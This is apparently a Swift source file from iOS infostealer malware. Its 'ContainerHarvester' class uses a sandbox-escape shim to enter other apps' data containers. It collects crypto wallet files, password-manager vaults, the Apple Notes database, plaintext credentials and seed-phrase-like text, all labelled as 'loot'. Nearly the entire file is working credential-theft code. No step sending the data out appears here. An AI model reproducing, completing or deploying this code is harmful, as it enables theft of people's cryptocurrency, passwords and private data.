import Foundation

struct LootItem {
    let kind: String
    let label: String
    let payload: String
    let size: Int
}

final class ContainerHarvester {

    private let roots = [
        "/private/var/mobile/Containers/Data/Application",
        "/private/var/mobile/Containers/Shared/AppGroup"
    ]

    private let walletBundles = [
        "io.metamask", "com.trustwallet.app", "com.coinbase",
        "com.phantom", "im.token", "com.rabby", "com.wallet.cake",
        "com.bitkeep", "com.exodus", "com.blockchain"
    ]

    private let passwordBundles = [
        "com.1password", "com.bitwarden", "com.lastpass",
        "com.dashlane", "com.agilebits", "com.keepersecurity"
    ]

    private let credentialNameHints = [
        "password", "passwd", "credential", "secret", "token", "vault", "keychain"
    ]

    func harvest() -> [LootItem] {
        var out: [LootItem] = []

        if nyx_hd_connect() != 0 {
            // hotd0g shim not present — fall back to own-container only
        }
        defer { nyx_hd_disconnect() }

        for root in roots {
            _ = nyx_hd_grant(root)
            guard let containers = try? FileManager.default.contentsOfDirectory(atPath: root) else { continue }

            for container in containers {
                let path = root + "/" + container
                let bundle = bundleId(for: path)

                if isWallet(bundle) {
                    out.append(contentsOf: harvestWalletContainer(path, bundle: bundle))
                } else if isPasswordManager(bundle) {
                    out.append(contentsOf: harvestCredentialContainer(path, bundle: bundle))
                } else if bundle.contains("mobilenotes") {
                    out.append(contentsOf: harvestNotes(path))
                } else {
                    out.append(contentsOf: scanPlaintext(path, bundle: bundle))
                }
            }
        }

        out.append(contentsOf: scanSeedPhrases())
        return out
    }

    // MARK: - Container helpers

    private func bundleId(for path: String) -> String {
        let plist = path + "/.com.apple.mobile_container_manager.metadata.plist"
        if let dict = NSDictionary(contentsOfFile: plist),
           let id = dict["MCMMetadataIdentifier"] as? String {
            return id
        }
        return (path as NSString).lastPathComponent
    }

    private func isWallet(_ bundle: String) -> Bool {
        walletBundles.contains { bundle.lowercased().contains($0) }
    }

    private func isPasswordManager(_ bundle: String) -> Bool {
        passwordBundles.contains { bundle.lowercased().contains($0) }
    }

    // MARK: - Wallet containers

    private func harvestWalletContainer(_ path: String, bundle: String) -> [LootItem] {
        var items: [LootItem] = []
        for sub in ["Documents", "Library", "Application Support"] {
            let dir = path + "/" + sub
            guard let files = try? FileManager.default.contentsOfDirectory(atPath: dir) else { continue }
            for f in files {
                let full = dir + "/" + f
                guard let data = readLimited(full), data.count > 0 else { continue }
                items.append(LootItem(
                    kind: "seed",
                    label: bundle + "/" + f,
                    payload: data.base64EncodedString(),
                    size: data.count
                ))
            }
        }
        return items
    }

    // MARK: - Password manager containers

    private func harvestCredentialContainer(_ path: String, bundle: String) -> [LootItem] {
        var items: [LootItem] = []
        for sub in ["Documents", "Library", "Application Support"] {
            let dir = path + "/" + sub
            guard let files = try? FileManager.default.contentsOfDirectory(atPath: dir) else { continue }
            for f in files {
                let lower = f.lowercased()
                let isVault = credentialNameHints.contains { lower.contains($0) }
                    || lower.hasSuffix(".sqlite") || lower.hasSuffix(".db")
                guard isVault else { continue }
                let full = dir + "/" + f
                guard let data = readLimited(full), data.count > 0 else { continue }
                items.append(LootItem(
                    kind: "password",
                    label: bundle + "/" + f,
                    payload: data.base64EncodedString(),
                    size: data.count
                ))
            }
        }
        return items
    }

    // MARK: - Notes

    private func harvestNotes(_ path: String) -> [LootItem] {
        var items: [LootItem] = []
        let db = path + "/NoteStore.sqlite"
        if let data = readLimited(db), data.count > 0 {
            items.append(LootItem(
                kind: "seed",
                label: "com.apple.mobilenotes/NoteStore.sqlite",
                payload: data.base64EncodedString(),
                size: data.count
            ))
        }
        return items
    }

    // MARK: - Plaintext credential scan

    private func scanPlaintext(_ path: String, bundle: String) -> [LootItem] {
        var items: [LootItem] = []
        guard let enumerator = FileManager.default.enumerator(atPath: path) else { return items }
        for case let rel as String in enumerator {
            let lower = rel.lowercased()
            let isCandidate = lower.hasSuffix(".json") || lower.hasSuffix(".txt")
                || lower.hasSuffix(".plist") || lower.hasSuffix(".csv")
                || lower.hasSuffix(".db") || lower.hasSuffix(".sqlite")
            guard isCandidate else { continue }
            let full = path + "/" + rel
            guard let data = readLimited(full), data.count > 0 else { continue }
            guard let text = String(data: data, encoding: .utf8) else { continue }
            if looksLikeCredentials(text) {
                items.append(LootItem(
                    kind: "password",
                    label: bundle + "/" + rel,
                    payload: text,
                    size: data.count
                ))
            }
        }
        return items
    }

    private func looksLikeCredentials(_ text: String) -> Bool {
        let lower = text.lowercased()
        let hits = ["password", "passwd", "\"pwd\"", "secret", "api_key", "access_token"]
        return hits.contains { lower.contains($0) }
    }

    // MARK: - BIP39 scan

    private func scanSeedPhrases() -> [LootItem] {
        var items: [LootItem] = []
        let wordCount = 12 // matches 12/24-word phrases by grouping
        guard let enumerator = FileManager.default.enumerator(atPath: "/private/var/mobile/Containers") else { return items }
        for case let rel as String in enumerator {
            let lower = rel.lowercased()
            guard lower.hasSuffix(".txt") || lower.hasSuffix(".json") || lower.hasSuffix(".plist") else { continue }
            let full = "/private/var/mobile/Containers/" + rel
            guard let data = readLimited(full), data.count > 0 else { continue }
            guard let text = String(data: data, encoding: .utf8) else { continue }
            let words = text.split { $0 == " " || $0 == "\n" || $0 == "\t" }
            if words.count >= wordCount && words.allSatisfy({ $0.count >= 3 && $0.allSatisfy(\.isLetter) }) {
                items.append(LootItem(
                    kind: "seed",
                    label: "bip39_scan/" + rel,
                    payload: text,
                    size: data.count
                ))
            }
        }
        return items
    }

    // MARK: - IO limit

    private func readLimited(_ path: String, max: Int = 2 * 1024 * 1024) -> Data? {
        guard let attrs = try? FileManager.default.attributesOfItem(atPath: path),
              let size = attrs[.size] as? NSNumber,
              size.intValue <= max else { return nil }
        return try? Data(contentsOf: URL(fileURLWithPath: path))
    }
}